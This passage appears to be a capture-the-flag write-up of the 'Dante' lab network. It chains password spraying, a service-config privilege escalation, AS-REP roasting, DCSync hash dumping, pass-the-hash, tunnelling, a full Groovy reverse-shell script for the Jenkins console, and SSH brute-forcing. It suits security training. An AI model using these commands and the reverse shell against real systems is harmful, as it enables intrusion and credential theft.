SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange9 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange10 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange11 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange12 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange13 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange14 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange15 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [-] DANTE-WS02\dharding:WestminsterOrange16 STATUS_LOGON_FAILURE 
SMB         172.16.1.101    445    DANTE-WS02       [+] DANTE-WS02\dharding:WestminsterOrange17 
```

`dharding:WestminsterOrange5`

```zsh
❯ proxychains -q nxc smb 172.16.1.101 -u dharding -p 'WestminsterOrange17' --shares
SMB         172.16.1.101    445    DANTE-WS02       [*] Windows 10 / Server 2019 Build 18362 x64 (name:DANTE-WS02) (domain:DANTE-WS02) (signing:False) (SMBv1:None)
SMB         172.16.1.101    445    DANTE-WS02       [+] DANTE-WS02\dharding:WestminsterOrange17 
SMB         172.16.1.101    445    DANTE-WS02       [*] Enumerated shares
SMB         172.16.1.101    445    DANTE-WS02       Share           Permissions     Remark
SMB         172.16.1.101    445    DANTE-WS02       -----           -----------     ------
SMB         172.16.1.101    445    DANTE-WS02       ADMIN$                          Remote Admin
SMB         172.16.1.101    445    DANTE-WS02       C$                              Default share
SMB         172.16.1.101    445    DANTE-WS02       IPC$            READ            Remote IPC
```

low priv as we can't read the `C$` or `ADMIN$` shares
checking evil-winrm

```zsh
❯ proxychains -q nxc winrm 172.16.1.101 -u dharding -p 'WestminsterOrange17'
WINRM       172.16.1.101    5985   DANTE-WS02       [*] Windows 10 / Server 2019 Build 18362 (name:DANTE-WS02) (domain:DANTE-WS02) 
WINRM       172.16.1.101    5985   DANTE-WS02       [+] DANTE-WS02\dharding:WestminsterOrange17 (Pwn3d!)
❯ proxychains -q evil-winrm -i 172.16.1.101 -u dharding -p 'WestminsterOrange17'
                                        
Evil-WinRM shell v3.9
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\dharding\Documents> type ..\Desktop\flag.txt
DANTE{superB4d_p4ssw0rd_FTW}
```

# Single or double quotes - 172.16.1.101

we have the user flag
time to root this 
searching files in the machine we find we have `C:\Program Files (x86)\IObit\IObit Uninstaller`
lets check the version of the uninstaller file

```Powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> (Get-Item unins000.exe).VersionInfo

ProductVersion   FileVersion      FileName
--------------   -----------      --------
                 51.1052.0.0      C:\Program Files (x86)\IObit\IObit Uninstaller\unins000.exe
```

moreover just to confirm

```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> (Get-Item IObitDownloader.exe).VersionInfo

ProductVersion   FileVersion      FileName
--------------   -----------      --------
9.0.0.0          9.0.0.100        C:\Program Files (x86)\IObit\IObit Uninstaller\IObitDownloader.exe
```
we have this version 9 vulnerable to LPE
but if we check `History.txt` we find that the changelogs are upto version 9.5 so this has to be version somewhere near 9.5

```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> type History.txt
What's new in IObit Uninstaller

v9.5
+ Install Monitor is free to all users to automatically log all changes made to your system during the program installation
...
...
```

checking services of IObit

```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller>  sc.exe qc IObitUnSvr
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: IObitUnSvr
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 0   IGNORE
        BINARY_PATH_NAME   :
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : IObit Uninstaller Service
        DEPENDENCIES       :
        SERVICE_START_NAME : LocalSystem
```

service running as `LocalSystem` (i.e., `NT AUTHORITY\SYSTEM`)

then I checked if we have any write primitive, but well no luck!
```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit> echo test.txt > test.txt
Access to the path 'C:\Program Files (x86)\IObit\test.txt' is denied.
At line:1 char:1
+ echo test.txt > test.txt
+ ~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : OpenError: (:) [Out-File], UnauthorizedAccessException
    + FullyQualifiedErrorId : FileOpenFailure,Microsoft.PowerShell.Commands.OutFileCommand
```

so then I checked if service DACL gave dharding rights to modify the config for `IObitUnSvr`

```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller>  sc.exe sdshow IObitUnSvr

D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCDCLCSWRPWPLORC;;;S-1-5-21-3529848291-2371357972-1873374923-1001)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)
```

```
D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)  
(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)  
(A;;CCDCLCSWRPWPLORC;;;S-1-5-21-3529848291-2371357972-1873374923-1001)  
(A;;CCLCSWLOCRRC;;;IU)  
(A;;CCLCSWLOCRRC;;;SU)
```

matching SID with dharding one's
```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> whoami /user

USER INFORMATION
----------------

User Name           SID
=================== ==============================================
dante-ws02\dharding S-1-5-21-3529848291-2371357972-1873374923-1001
```

SID matches!

`CCDCLCSWRPWPLORC` here the imp rights are `DC: SERVICE_CHANGE_CONFIG` , `RP: SERVICE_START` , `WP: SERVICE_STOP`

now then I changed the Binary Path which was empty in the config at start and restart it

```powershell
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> sc.exe config IObitUnSvr binPath= "cmd.exe /c net user pwned P@ssw0rd123! /add && net localgroup administrators pwned /add"
[SC] ChangeServiceConfig SUCCESS
*Evil-WinRM* PS C:\Program Files (x86)\IObit\IObit Uninstaller> sc.exe start IObitUnSvr
[SC] StartService FAILED 1053:

The service did not respond to the start or control request in a timely fashion.
```

config was changed and we got start failed error because cmd was not a real win service in this machine but that command still got executed as `SYSTEM`
now checking the user we created
`net user pwned`
`net localgroup administrators`

the imp output from that is

```powershell
User name                    pwned
Account active               Yes

Local Group Memberships      *Administrators       *Users
The command completed successfully.

Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
pwned
The command completed successfully.
```

now logging into the account with `evil-winrm`

```zsh
❯ proxychains -q evil-winrm -i 172.16.1.101 -u pwned -p 'P@ssw0rd123!'
                                        
Evil-WinRM shell v3.9
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\pwned\Documents>
```
and then
```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat flag.txt
DANTE{Qu0t3_I_4M_secure!_unQu0t3}
```

# It's getting hot in here - 172.16.2.5

after exploring on dc01 we find another ip `172.16.2.5`

```cmd
C:\Users>for /L %s in (1,1,20) do @for /L %i in (1,1,254) do @ping -n 1 -w 250 172.16.%s.%i | find "TTL=" >nul && echo 172.16.%s.%i
for /L %s in (1,1,20) do @for /L %i in (1,1,254) do @ping -n 1 -w 250 172.16.%s.%i | find "TTL=" >nul && echo 172.16.%s.%i
172.16.1.5
172.16.1.10
172.16.1.12
172.16.1.13
172.16.1.17
172.16.1.19
172.16.1.20
172.16.1.100
172.16.1.101
172.16.1.102
172.16.2.5

```

for PS : `1..30 | % { $s=$_; 1..254 | % { $ip="172.16.$s.$_"; if (ping.exe -n 1 -w 250 $ip | sls "TTL=" -Quiet) { $ip } } }`

so to pivot we first transfer `chisel.exe` to dc01 (`172.16.1.20`)
`certutil -urlcache -f http://172.16.1.100:8000/chisel.exe chisel.exe`

and `chisel` linux static binary to `10.10.110.100`

then we start a new terminal with ssh and a local forward
`ssh -N -L 1081:127.0.0.1:1081 -i id_rsa root@10.10.110.100`

and then start our chisel on nix01
`root@DANTE-WEB-NIX01:~# ./chisel server -p 9001 --reverse`

and on dc01
`chisel.exe client 172.16.1.100:9001 R:127.0.0.1:1081:socks`

the pivot is set up
now on our machine we just need to make a new proxychains file with the following parameters to interact with `172.16.2.5`

```zsh
❯ cat proxychains2.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1081
```


`windows/meterpreter/bind_tcp` for `meterpreter` session
`windows/shell_bind_tcp` for normal cmd shell

now since the latency of `dc01` and `172.16.2.5` was very low so using portscan via msf was a better option

```zsh
[*] Using auxiliary/scanner/portscan/tcp
msf auxiliary(scanner/portscan/tcp) > set RHOSTS 172.16.2.5
RHOSTS => 172.16.2.5
msf auxiliary(scanner/portscan/tcp) > set THREADS 1000
THREADS => 10
msf auxiliary(scanner/portscan/tcp) > run
[+] 172.16.2.5            - 172.16.2.5:53 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:88 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:139 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:135 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:389 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:445 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:464 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:593 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:636 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:3269 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:3268 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:5985 - TCP OPEN
[+] 172.16.2.5            - 172.16.2.5:9389 - TCP OPEN
[*] 172.16.2.5            - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

that seems like another domain controller

```zsh
❯ proxychains -q -f proxychains2.conf nxc smb 172.16.2.5
SMB         172.16.2.5      445    DANTE-DC02       [*] Windows 10 / Server 2019 Build 17763 x64 (name:DANTE-DC02) (domain:DANTE.ADMIN) (signing:True) (SMBv1:None) (Null Auth:True)
```

well yes it indeed is! DC02

trying kerbrute for userenum using users we found in xlsx file
but since kerbrute was not working reliably through socks and proxychains
so we local forward port 88 to 127.0.0.1

DC01: `chisel.exe client 172.16.1.100:9001 R:127.0.0.1:88:172.16.2.5:88`
and on our machine
`sudo ssh -N -L 88:127.0.0.1:88 -i id_rsa root@10.10.110.100`

we can see chisel server detected the tun
`server: session#1: tun: proxy#R:127.0.0.1:88=>172.16.2.5:88: Listening`
and
`server: session#2: tun: proxy#R:127.0.0.1:1081=>socks: Listening`

now kerbrute

```zsh
❯ kerbrute userenum -d DANTE.ADMIN --dc 127.0.0.1 DANTE-DC01/user.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 06/02/26 - Ronnie Flathers @ropnop

2026/06/02 23:47:30 >  Using KDC(s):
2026/06/02 23:47:30 >  	127.0.0.1:88

2026/06/02 23:47:30 >  [+] VALID USERNAME:	jbercov@DANTE.ADMIN
2026/06/02 23:47:31 >  Done! Tested 19 usernames (1 valid) in 1.273 seconds
```

checking password policy: `proxychains -q -f proxychains2.conf nxc smb 172.16.2.5 -u '' -p '' --pass-pol`

several bruteforce attempts for password failed
`❯ kerbrute bruteuser -d DANTE.ADMIN --dc 127.0.0.1 DANTE-DC01/pass.txt jbercov`

`❯ proxychains -q -f proxychains2.conf nxc smb 172.16.2.5 -u jbercov -p DANTE-DC01/pass.txt --continue-on-success`
`❯ proxychains -q -f proxychains2.conf nxc ldap 172.16.2.5 -u jbercov -p DANTE-DC01/pass.txt --continue-on-success`
`❯ proxychains -q -f proxychains2.conf nxc winrm 172.16.2.5 -u jbercov -p DANTE-DC01/pass.txt --continue-on-success`

now we try as-rep roasting on `jbercov`

```zsh
❯ GetNPUsers.py DANTE.ADMIN/jbercov -dc-ip 127.0.0.1 -no-pass
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Getting TGT for jbercov
$krb5asrep$23$jbercov@DANTE.ADMIN:018c33b39b0c07e87223f6ea18cf1dfd$9ea1487508e321134f9a51f274cce2fa6c7c89fbb040b286180c37747722c0e11b37bdb45bbed657344fe111cd80fd5309f4f00bf092b60bc00d21aafb749346e0bf3d46a7d9a08656027342bd4ad19d1d8f73c49d072c85e48070bfd38dc4c0896648efb637ec373fa8d73791f19b85422c0f212abf238aec69fe089b5386027e40311cef5dd20c322d8da165c8d1bc1eb96a225e2a95abb5498edd6e2ab533a626776f766ce5eff4039dbbb344a74265ae71d0a2fcc6716b64c4e501a7ad2a0c7ba1ef6653551e540e5f1cffa897b1da9c98ad941bd1a9c64afd8d08c61bb8dfc270e8e018840919b1
```

cracking with `rockyou.txt`

```
❯ john --wordlist=/usr/share/wordlists/rockyou.txt DANTE-DC02/jbercov.txt
Warning: detected hash type "krb5asrep", but the string is also recognized as "krb5asrep-aes-opencl"
Use the "--format=krb5asrep-aes-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 128/128 AVX 4x])
Will run 16 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
myspace7         ($krb5asrep$23$jbercov@DANTE.ADMIN)
1g 0:00:00:00 DONE (2026-06-03 00:09) 25.00g/s 358400p/s 358400c/s 358400C/s gucci1..chanda
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

nice! password cracked!

```zsh
❯ proxychains -q -f proxychains2.conf nxc winrm 172.16.2.5 -d DANTE.ADMIN -u jbercov -p 'myspace7'
WINRM       172.16.2.5      5985   DANTE-DC02       [*] Windows 10 / Server 2019 Build 17763 (name:DANTE-DC02) (domain:DANTE.ADMIN) 
WINRM       172.16.2.5      5985   DANTE-DC02       [+] DANTE.ADMIN\jbercov:myspace7 (Pwn3d!)
```

now we connect to dc01 with evil-winrm and get the flag

```zsh
❯ proxychains -q -f proxychains2.conf evil-winrm -i 172.16.2.5 -u jbercov -p myspace7
...
...
*Evil-WinRM* PS C:\Users\jbercov\Desktop> type flag.txt
DANTE{Im_too_hot_Im_K3rb3r045TinG!}
*Evil-WinRM* PS C:\Users\jbercov\Desktop> 
```


# One misconfig to rule them all... 172.16.2.5

Now it was time to use bloodhound to find abuse paths

![[images/Dante/bloodhound.png]]

we have `DCSync` so I then tried `secretsdump.py` from `Impacket`

```zsh
❯ proxychains -q -f proxychains2.conf secretsdump.py DANTE.ADMIN/jbercov:'myspace7'@172.16.2.5
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4c827b7074e99eefd49d05872185f7f8:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:2e5f00bc433acee0ae72f622450bd63c:::
DANTE.ADMIN\jbercov:1106:aad3b435b51404eeaad3b435b51404ee:2747def689b576780fe2339fd596688c:::
DANTE-DC02$:1000:aad3b435b51404eeaad3b435b51404ee:b3ccd8504d4c3368a956a9659dfcf807:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:0652a9eb0b8463a8ca287fc5d099076fbbd5f1d4bc0b94466ccbcc5c4a186095
Administrator:aes128-cts-hmac-sha1-96:08f140624c46af979044dde5fff44cfd
Administrator:des-cbc-md5:8ac752cea84f4a10
krbtgt:aes256-cts-hmac-sha1-96:a696318416d7e5d58b1b5763f1a9b7f2aa23ca743ac3b16990e5069426d4bc46
krbtgt:aes128-cts-hmac-sha1-96:783ecc93806090e2b21d88160905dc36
krbtgt:des-cbc-md5:dcbff8a80b5b343e
DANTE.ADMIN\jbercov:aes256-cts-hmac-sha1-96:5b4b2e67112ac898f13fc8b686c07a43655c5b88c9ba7e5b48b1383bc5b3a3b6
DANTE.ADMIN\jbercov:aes128-cts-hmac-sha1-96:489ca03ed99b1cb73e7a28c242328d0d
DANTE.ADMIN\jbercov:des-cbc-md5:c7e08938cb7f929d
DANTE-DC02$:aes256-cts-hmac-sha1-96:f40a77172b6b36c1cb4f52c19488de7bd839d0a70b52b11662f9a41218547241
DANTE-DC02$:aes128-cts-hmac-sha1-96:ee31186813275e6de485e04980ae30d2
DANTE-DC02$:des-cbc-md5:b0ae70c15e9462bf
[*] Cleaning up... 
```

NTLM hashes!
lets verify it using nxc

```zsh
❯ proxychains -q -f proxychains2.conf nxc smb 172.16.2.5 -d DANTE.ADMIN -u Administrator -H 4c827b7074e99eefd49d05872185f7f8
SMB         172.16.2.5      445    DANTE-DC02       [*] Windows 10 / Server 2019 Build 17763 x64 (name:DANTE-DC02) (domain:DANTE.ADMIN) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         172.16.2.5      445    DANTE-DC02       [+] DANTE.ADMIN\Administrator:4c827b7074e99eefd49d05872185f7f8 (Pwn3d!)
❯ proxychains -q -f proxychains2.conf nxc winrm 172.16.2.5 -d DANTE.ADMIN -u Administrator -H 4c827b7074e99eefd49d05872185f7f8
WINRM       172.16.2.5      5985   DANTE-DC02       [*] Windows 10 / Server 2019 Build 17763 (name:DANTE-DC02) (domain:DANTE.ADMIN) 
WINRM       172.16.2.5      5985   DANTE-DC02       [+] DANTE.ADMIN\Administrator:4c827b7074e99eefd49d05872185f7f8 (Pwn3d!)'
```

and now we use `pass-the-hash` on `DC02`

```zsh
❯ proxychains -q -f proxychains2.conf evil-winrm -i 172.16.2.5 -u Administrator -H 4c827b7074e99eefd49d05872185f7f8
...
...
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         1/8/2021   1:59 PM             20 flag.txt
-a----        12/4/2020   1:15 AM            170 Note.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type flag.txt
DANTE{DC_or_Marvel?}
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type Note.txt
You were supposed to find this subnet via enumerating the browser history files on DC01.

172.16.1.10 can also pivot to this box, it may be a bit more stable than DC01.
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 
```

note says something very relieving, now we dont have to use chisel and the complex setup
ssh pivot will work 

# Very well, sir - 172.16.1.19

now on nix02 I added my public key to the root .ssh folder

```zsh
ssh-keygen -f nix02_root -N ''
cat nix02_root.pub
```

on nix02 root shell

```zsh
mkdir -p /root/.ssh
echo 'PUBLIC_KEY' >> /root/.ssh/authorized_keys
chown -R root:root /root/.ssh
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
```

now I can pivot
`proxychains -q ssh -D 1082 -i nix02_root root@172.16.1.10`

proxychains3.conf
```conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1082
```

nix02 has

```
172.16.1.10/16  
172.16.0.0/16 dev ens160
```
so we need to fix it with a specific route
`ip route add 172.16.2.0/24 via 172.16.1.1 dev ens160`

```Powershell
*Evil-WinRM* PS C:\Users\jbercov\Documents> 1..30 | % { $s=$_; 1..254 | % { $ip="172.16.$s.$_"; if (ping.exe -n 1 -w 250 $ip | sls "TTL=" -Quiet) { $ip } } }
172.16.1.20
172.16.2.5
172.16.2.101
```

we see another host reachable from DC02
but we will continue first with contents of DC02's Documents Folder
we see a .bat file in Documents in `DC02`
```
*Evil-WinRM* PS C:\Users\Administrator\Documents> ls


    Directory: C:\Users\Administrator\Documents


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        7/14/2020   1:01 PM             50 Jenkins.bat
```

```zsh
❯ cat Jenkins.bat
net user Admin_129834765 SamsungOctober102030 /add
```

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.19
[sudo] password for nicetrykiddo: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 06:10 +0530
Stats: 0:01:23 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 22.60% done; ETC: 06:16 (0:04:44 remaining)
Stats: 0:03:28 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 74.40% done; ETC: 06:15 (0:01:12 remaining)
Stats: 0:04:19 elapsed; 0 hosts completed (1 up), 1 undergoing Connect Scan
Connect Scan Timing: About 86.80% done; ETC: 06:15 (0:00:39 remaining)
Nmap scan report for 172.16.1.19
Host is up (0.00s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT     STATE SERVICE
80/tcp   open  http
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 313.97 seconds
```

port 80 has directory listing with empty folder so nothing there...
and 8080 has jenkins running
trying to login with the credentials from bat file
`Admin_129834765:SamsungOctober102030`

`http://172.16.1.19:8080/job/FLAG_HERE/`
reveals
`DANTE{to_g0_4ward_y0u_mus7_g0_back}`

# We're going round in circles - 172.16.1.19

now we can exploit jenkins by writing groovy script in `Manage Jenkins -> Script Console`
`https://gist.githubusercontent.com/frohoff/fed1ffaab9b9beeb1c76/raw/7cfa97c7dc65e2275abfb378101a505bfb754a95/revsh.groovy`

we can  update the host and port and string cmd accordingly
```
String host="TUN0";
int port=4444;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

connection received

```zsh
❯ nc -lnvp 4444
Listening on 0.0.0.0 4444
Connection received on 10.10.110.3 63743
python3 -c "import pty; pty.spawn('/bin/bash')"
jenkins@DANTE-NIX07:/$ id
id
uid=126(jenkins) gid=133(jenkins) groups=133(jenkins)
```

we have 2 users

```
jenkins@DANTE-NIX07:/home$ ls
ian  lou
```

now running `pspy` reveals something interesting
```zsh
UID=0 PID=1 | /sbin/init auto noprompt
UID=0 PID=16052 | /usr/sbin/CRON -f
UID=0 PID=16055 | /bin/bash mysql -u ian -p VPN123ZXC
UID=0 PID=16054 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
UID=0 PID=16056 | /usr/sbin/CRON -f
UID=0 PID=16058 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
UID=0 PID=16057 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
UID=0 PID=16059 | /usr/sbin/CRON -f
UID=0 PID=16061 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
UID=0 PID=16060 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
```

A Cron Job with credentials!
lets try the same credentials on `ian`'s account

```zsh
jenkins@DANTE-NIX07:/$ su - ian
su - ian
Password: VPN123ZXC

ian@DANTE-NIX07:~$ id
id
uid=1001(ian) gid=1001(ian) groups=1001(ian),6(disk)
```

and we're in!
interesting `disk` group
immediately looking

```zsh
ian@DANTE-NIX07:~$ df -h
df -h
Filesystem      Size  Used Avail Use% Mounted on
udev            1.9G     0  1.9G   0% /dev
tmpfs           391M  1.9M  390M   1% /run
/dev/sda5        14G  8.0G  5.2G  61% /
tmpfs           2.0G     0  2.0G   0% /dev/shm
tmpfs           5.0M     0  5.0M   0% /run/lock
tmpfs           2.0G     0  2.0G   0% /sys/fs/cgroup
/dev/loop2       56M   56M     0 100% /snap/core18/2253
/dev/loop4       62M   62M     0 100% /snap/core20/1242
/dev/loop3       52M   52M     0 100% /snap/snap-store/518
/dev/loop1      128K  128K     0 100% /snap/bare/5
/dev/loop5      219M  219M     0 100% /snap/gnome-3-34-1804/66
/dev/loop0       56M   56M     0 100% /snap/core18/1997
/dev/loop6      219M  219M     0 100% /snap/gnome-3-34-1804/77
/dev/loop8      248M  248M     0 100% /snap/gnome-3-38-2004/87
/dev/loop7       65M   65M     0 100% /snap/gtk-common-themes/1514
/dev/loop9       66M   66M     0 100% /snap/gtk-common-themes/1519
/dev/loop10      33M   33M     0 100% /snap/snapd/11588
/dev/loop11      43M   43M     0 100% /snap/snapd/14066
/dev/loop12      55M   55M     0 100% /snap/snap-store/558
/dev/sda1       511M  4.0K  511M   1% /boot/efi
tmpfs           391M   32K  391M   1% /run/user/1000
tmpfs           391M  8.0K  391M   1% /run/user/126
ian@DANTE-NIX07:~$ debugfs /dev/sda5
debugfs /dev/sda5
debugfs 1.45.5 (07-Jan-2020)
debugfs:  mkdir test
mkdir test
mkdir: Filesystem opened read/only
debugfs:  cat /root/flag.txt
cat /root/flag.txt
DANTE{g0tta_<3_ins3cur3_GROupz!}
debugfs:  
```

disk group priv esc!

# My cup runneth over - 172.16.2.101

back to `172.16.2.101` from the last scan
since doing a portscan from `dc01` would be faster I made a `meterpreter` session 

```zsh
use exploit/windows/smb/psexec
set RHOSTS 172.16.2.5
set SMBDomain DANTE.ADMIN
set SMBUser Administrator
set SMBPass aad3b435b51404eeaad3b435b51404ee:4c827b7074e99eefd49d05872185f7f8
set Proxies socks5:127.0.0.1:1082
set payload windows/x64/meterpreter/bind_tcp
set LPORT 4446
```

```zsh
msf exploit(windows/smb/psexec) > run
[*] 172.16.2.5:445 - Connecting to the server...
[*] 172.16.2.5:445 - Authenticating to 172.16.2.5:445|DANTE.ADMIN as user 'Administrator'...
[*] 172.16.2.5:445 - Selecting PowerShell target
[*] 172.16.2.5:445 - Executing the payload...
[+] 172.16.2.5:445 - Service start timed out, OK if running a command or non-service executable...
[*] Started bind TCP handler against 172.16.2.5:4446
[*] Sending stage (248902 bytes) to 172.16.2.5
[*] Meterpreter session 1 opened (127.0.0.1:40689 -> 127.0.0.1:1082) at 2026-06-03 04:19:07 +0530

meterpreter > run autoroute -s 172.16.2.0/24
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]
[*] Adding a route to 172.16.2.0/255.255.255.0...
[+] Added route to 172.16.2.0/255.255.255.0 via 172.16.2.5
[*] Use the -p option to list all active routes
meterpreter > background
[*] Backgrounding session 1...
msf exploit(windows/smb/psexec) > route print

IPv4 Active Routing Table
=========================

   Subnet             Netmask            Gateway
   ------             -------            -------
   172.16.2.0         255.255.255.0      Session 1

[*] There are currently no IPv6 routes defined.
msf exploit(windows/smb/psexec) > use auxiliary/scanner/portscan/tcp
msf auxiliary(scanner/portscan/tcp) > set RHOSTS 172.16.2.101
RHOSTS => 172.16.2.101
msf auxiliary(scanner/portscan/tcp) > set PORTS 1-10000
PORTS => 1-10000
msf auxiliary(scanner/portscan/tcp) > set THREADS 500
THREADS => 500
msf auxiliary(scanner/portscan/tcp) > run
[+] 172.16.2.101          - 172.16.2.101:22 - TCP OPEN
```

only port 22 open for ssh
after trying users and pass from xlsx file
we still have user julian from NIX04 (`172.16.1.12`) to test
we can use hydra for that
but first we need to pivot!
since we can interact with `nix02` with our default proxychains
we start a chisel there as `nix02` can directly interact with `dc02`
`root@DANTE-NIX02:~# ./chisel server -p 9002 --reverse`
and
`*Evil-WinRM* PS C:\Users\Administrator\Documents> .\ch.exe client 172.16.1.10:9002 R:127.0.0.1:1083:socks`
on `dc02`
now a new config file
```conf
❯ cat pc-dc02.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1083
```
and finally on our machine
`❯ proxychains -q ssh -N -L 1083:127.0.0.1:1083 -i nix02_root root@172.16.1.10`

now we can interact with `172.16.2.101`

```zsh
❯ proxychains -q -f pc-dc02.conf nc -vz 172.16.2.101 22
proxychains -q -f pc-dc02.conf nmap -sT -Pn -n -p22,80,445,3389,5985 172.16.2.101
Connection to 172.16.2.101 22 port [tcp/ssh] succeeded!
```

but since it was only port 22 we couldve just forwarded the single port
on `DC02` : `.\ch.exe client 172.16.1.10:9002 R:127.0.0.1:2222:172.16.2.101:22`
on our machine : `proxychains -q ssh -N -L 2222:127.0.0.1:2222 -i nix02_root root@172.16.1.10`

now bruteforce:
```zsh
❯ hydra -l julian -P /usr/share/wordlists/rockyou.txt -s 2222 -t 4 -f ssh://127.0.0.1
...
...
[DATA] attacking ssh://127.0.0.1:2222/
[22][ssh] host: 127.0.0.1:7778 login: julian password: manchesterunited
```

we have the password `manchesterunited`

```zsh
julian@DANTE-ADMIN-NIX05:~$ id
